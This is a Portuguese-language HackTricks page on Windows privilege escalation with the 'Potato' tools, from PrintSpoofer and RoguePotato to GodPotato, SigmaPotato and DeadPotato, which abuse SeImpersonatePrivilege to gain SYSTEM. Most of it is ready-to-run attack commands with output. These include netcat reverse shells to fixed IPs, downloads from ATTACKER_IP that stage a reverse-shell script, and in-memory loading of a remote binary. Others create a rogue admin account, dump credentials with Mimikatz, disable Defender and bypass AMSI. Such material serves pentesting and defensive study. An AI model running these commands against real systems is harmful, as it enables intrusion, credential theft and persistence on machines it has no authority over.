# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato não funciona** no Windows Server 2019 e no Windows 10, versão 1809 ou posterior. No entanto, [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) podem ser usados para **aproveitar os mesmos privilégios e obter acesso no nível de `NT AUTHORITY\SYSTEM`** . Esta [publicação do blog](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) analisa detalhadamente a ferramenta `PrintSpoofer`, que pode ser usada para abusar dos privilégios de representação em hosts Windows 10 e Server 2019 nos quais o JuicyPotato já não funciona.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Uma alternativa moderna, mantida com frequência em 2024–2025, é o SigmaPotato (um fork do GodPotato), que adiciona uso de reflexão .NET/em memória e suporte ampliado a sistemas operacionais. Veja abaixo uma utilização rápida e o repositório nas Referências.

Páginas relacionadas para contexto e técnicas manuais:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Requisitos e problemas comuns

Todas as técnicas a seguir dependem do abuso de um serviço privilegiado com capacidade de representação, a partir de um contexto que tenha um destes privilégios:

- SeImpersonatePrivilege (o mais comum) ou SeAssignPrimaryTokenPrivilege
- Não é necessária alta integridade se o token já tiver SeImpersonatePrivilege (comum em muitas contas de serviço, como IIS AppPool, MSSQL etc.)

Verifique os privilégios rapidamente:

```cmd
whoami /priv | findstr /i impersonate
```

Notas operacionais:

- Se o seu shell estiver sendo executado com um token restrito sem SeImpersonatePrivilege (comum para Local Service/Network Service em alguns contextos), recupere os privilégios padrão da conta usando FullPowers e execute um Potato. Exemplo: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Um token de processo pode ter menos privilégios do que outro token da mesma conta de serviço ou sessão de logon. Em algumas configurações, um cliente de pipe nomeado na mesma sessão pode expor um token diferente com SeImpersonatePrivilege, mas `RequiredPrivileges`, configurado para o serviço, e `whoami /priv` descrevem coisas diferentes e não comprovam que esse token esteja disponível. Verifique o token real antes de considerar um caminho de representação.
- O PrintSpoofer requer que o serviço Print Spooler esteja em execução e acessível pelo endpoint RPC local (spoolss). Em ambientes reforçados nos quais o Spooler foi desativado após o PrintNightmare, prefira RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- O RoguePotato requer um resolvedor OXID acessível pela porta TCP/135. Se a saída estiver bloqueada, use um redirecionador/encaminhador de porta (veja o exemplo abaixo). Verifique os sinalizadores compatíveis com a versão em uso.
- EfsPotato/SharpEfsPotato abusam do MS-EFSR; se um pipe estiver bloqueado, tente outros pipes (lsarpc, efsrpc, samr, lsass, netlogon).
- O erro 0x6d3 durante RpcBindingSetAuthInfo normalmente indica um serviço de autenticação RPC desconhecido/não compatível; tente outro pipe/transporte ou verifique se o serviço de destino está em execução.
- Forks “faz-tudo”, como DeadPotato, incluem módulos de payload adicionais (Mimikatz/SharpHound/Defender desativado) que gravam em disco; espere maior detecção por EDR em comparação com as versões originais enxutas.

## <span class="translation-source-anchor" id="quick-demo"></span>Demonstração rápida

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Você pode usar -i para iniciar um processo interativo no console atual ou -c para executar um comando de uma linha.
- Requer o serviço Spooler. Se estiver desativado, isso falhará.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

No [uso upstream](https://github.com/antonioCoco/RoguePotato#usage), `-e` fornece o comando, `-l` seleciona a porta do resolvedor local e o `-c` opcional seleciona um CLSID. Se a ativação COM iniciar um serviço cujo caminho do executável já foi modificado, esse serviço poderá executar o comando alterado independentemente da representação do token; inspecione a configuração do serviço antes de atribuir a execução observada como SYSTEM a essa técnica.

Se a porta 135 de saída estiver bloqueada, redirecione o resolvedor OXID via socat no seu redirecionador:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato é uma primitiva mais recente de abuso de COM, lançada no fim de 2022, que tem como alvo o serviço **PrintNotify** em vez do Spooler/BITS. O binário instancia o servidor COM PrintNotify, substitui um `IUnknown` falso e, em seguida, aciona um callback privilegiado por meio de `CreatePointerMoniker`. Quando o serviço PrintNotify (executado como **SYSTEM**) se conecta de volta, o processo duplica o token retornado e inicia a carga útil fornecida com privilégios totais.<sup>[[13]](#references)</sup>

Principais observações operacionais:

* Funciona no Windows 10/11 e no Windows Server 2012–2022, desde que o serviço Print Workflow/PrintNotify esteja instalado (ele está presente mesmo quando o Spooler legado é desativado após o PrintNightmare).
* Requer que o contexto de chamada tenha o **SeImpersonatePrivilege** (comum em contas de serviço IIS APPPOOL, MSSQL e tarefas agendadas).
* Aceita um comando direto ou um modo interativo para que você possa permanecer no console original. Exemplo:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Como é totalmente baseado em COM, não são necessários listeners de named pipe nem redirecionadores externos, o que o torna um substituto direto em hosts nos quais o Defender bloqueia a associação RPC do RoguePotato.

Operadores como o Ink Dragon executam o PrintNotifyPotato imediatamente após obter RCE via ViewState no SharePoint para passar do processo de trabalho `w3wp.exe` para SYSTEM antes de instalar o ShadowPad.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Dica: se um dos pipes falhar ou o EDR bloqueá-lo, tente os outros pipes compatíveis:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- Funciona no Windows 8/8.1–11 e no Server 2012–2022 quando o SeImpersonatePrivilege está presente.
- Obtenha o binário correspondente ao runtime instalado (por exemplo, `GodPotato-NET4.exe` em versões modernas do Server 2022).
- Se o seu primitivo de execução inicial for um webshell/UI com tempos limite curtos, prepare o payload como um script e peça ao GodPotato para executá-lo, em vez de usar um comando inline longo.<sup>[[12]](#references)</sup>

Padrão rápido de preparação a partir de uma raiz da Web do IIS com permissão de gravação:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![imagem](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

O DCOMPotato oferece duas variantes direcionadas a objetos DCOM de serviço que usam RPC_C_IMP_LEVEL_IMPERSONATE por padrão. Compile ou use os binários fornecidos e execute seu comando:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (fork atualizado do GodPotato)

O SigmaPotato adiciona recursos modernos, como execução em memória por meio de reflexão do .NET e um auxiliar de shell reverso do PowerShell.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Vantagens adicionais nas compilações de 2024–2025 (v1.2.x):
- Opção integrada de shell reverso `--revshell` e remoção do limite de 1.024 caracteres do PowerShell, para que você possa disparar payloads longos que contornam o AMSI de uma só vez.
- Sintaxe compatível com reflexão (`[SigmaPotato]::Main()`), além de um truque rudimentar de evasão de AV por meio de `VirtualAllocExNuma()` para confundir heurísticas simples.
- `SigmaPotatoCore.exe` separado, compilado para .NET 2.0, destinado a ambientes PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (reformulação do GodPotato de 2024 com módulos)

O DeadPotato mantém a cadeia de representação OXID/DCOM do GodPotato, mas incorpora auxiliares de pós-exploração para que os operadores possam obter imediatamente privilégios de SYSTEM e realizar persistência/coleta sem ferramentas adicionais.<sup>[[15]](#references)</sup>

Módulos comuns (todos exigem SeImpersonatePrivilege):

- `-cmd "<cmd>"` — iniciar um comando arbitrário como SYSTEM.
- `-rev <ip:port>` — shell reverso rápido.
- `-newadmin user:pass` — criar um administrador local para persistência.
- `-mimi sam|lsa|all` — instalar e executar o Mimikatz para despejar credenciais (grava no disco e gera bastante ruído).
- `-sharphound` — executar a coleta do SharpHound como SYSTEM.
- `-defender off` — desativar a proteção em tempo real do Defender (gera bastante ruído).

Exemplos de comandos de uma linha:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Como inclui binários extras, espere mais alertas de AV/EDR; use o GodPotato/SigmaPotato, mais enxutos, quando a discrição for importante.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [PrintSpoofer – Explorando privilégios de representação no Windows 10 e no Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Não existe mais JuicyPotato? História antiga, bem-vindo RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Restaurar os privilégios padrão do token para contas de serviço](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — vazamento de NTLM pelo WMP → junção NTFS para a raiz da web, RCE → FullPowers + GodPotato para SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — macro do LibreOffice → webshell do IIS → GodPotato para SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Por dentro do Ink Dragon: revelando a rede de retransmissão e o funcionamento interno de uma operação ofensiva furtiva](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – reformulação do GodPotato com módulos pós-exploit integrados](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
